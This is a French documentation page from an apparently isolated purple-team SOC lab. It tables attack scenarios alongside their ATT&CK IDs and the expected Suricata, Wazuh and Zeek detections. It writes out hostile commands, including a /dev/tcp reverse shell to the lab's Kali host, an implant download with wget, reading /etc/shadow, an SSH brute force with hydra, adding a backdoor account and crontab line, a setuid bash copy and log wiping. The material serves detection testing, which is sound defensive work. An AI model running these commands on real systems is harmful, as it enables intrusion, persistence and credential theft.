# Scénarios d'attaque (lot 6) — matière du registre L4

Fichiers : [`purple/scenarios/`](../../purple/scenarios/). Toutes les attaques
partent de Kali (192.168.10.10) vers la cible (192.168.10.20) ou le leurre
(192.168.10.30), **uniquement après la preuve d'isolement**.

| ID | Scénario | Commande principale | ATT&CK | Détections attendues |
|---|---|---|---|---|
| benign | activité légitime | navigation web, administration | — | aucune (faux positifs) |
| S1 | scan de ports et services | `nmap -sS -p 1-1024`, `nmap -sV` | T1046 | Suricata 1000001, Zeek `SOCLab::Port_Scan`, alerte SOC-ALR-01 |
| S2 | brute force SSH | `hydra -l webadmin -P ssh-passwords.txt -t 4 -f` | T1110.001 | Wazuh 100100, Suricata 1000007, Zeek SSH, SOC-COR-01 |
| S3 | scan web + injection SQL | `nikto` 2 min, `sqlmap` sur DVWA (session authentifiée) | T1190, T1595.002, T1595.003 | Suricata 1000002-1000004 (T1190), 1000005 (T1595.002), 1000012 (T1595.003), Wazuh 100104, Zeek SQLi |
| S4 | compte compromis | SSH webadmin, `useradd backdoor`, ligne ajoutée à `/etc/crontab` | T1078, T1136.001, T1053.003 | Wazuh 100101, 100102, 100106, FIM |
| S5 | inondation SYN limitée | `hping3 -S -p 80 -i u100000 -c 300` | T1498.001 | Suricata 1000008 |
| X1 | clé SSH ajoutée | ajout dans `authorized_keys` | T1098.004 | Wazuh 100107 |
| X2 | shell inversé | `bash -i >& /dev/tcp/192.168.10.10/4444` | T1059.004 | Wazuh 100111, Suricata 1000010 |
| X3 | transfert d'outil | `wget` de `lab-implant.sh` depuis Kali:8080 | T1105 | Wazuh 100112, Suricata 1000011 |
| X4 | bit setuid | `chmod u+s` sur une copie de bash | T1548.001 | Wazuh 100109 |
| X5 | lecture de `/etc/shadow` | `cat /etc/shadow` | T1003.008 | Wazuh 100108 |
| X6 | effacement de journal | journal de test vidé par `sh -c ': > fichier'` | T1070.002 | Wazuh 100110 |
| X7 | pulvérisation | un mot de passe sur 10 comptes | T1110.003 | Wazuh 100113 |
| X8 | vol du `.env` piégé (lot 9) | `curl /backup/.env` | T1552.001 | Suricata 1000009, Wazuh 100105 |
| X9 | mouvement latéral (lot 9) | SSH `backup@backup01` avec les identifiants volés | T1021.004 | Cowrie, Wazuh 100121 |

Chaque scénario qui modifie la cible a une étape `cleanup` (compte supprimé,
ligne retirée, fichier effacé) : la campagne est rejouable.

Enchaînement du cahier : **S1 puis S2** déclenche la corrélation
`SOC-COR-01 Scan puis brute force` ; **S3 → X8 → X9** est la chaîne
« exploitation → vol d'identifiants → mouvement latéral » de la déception.
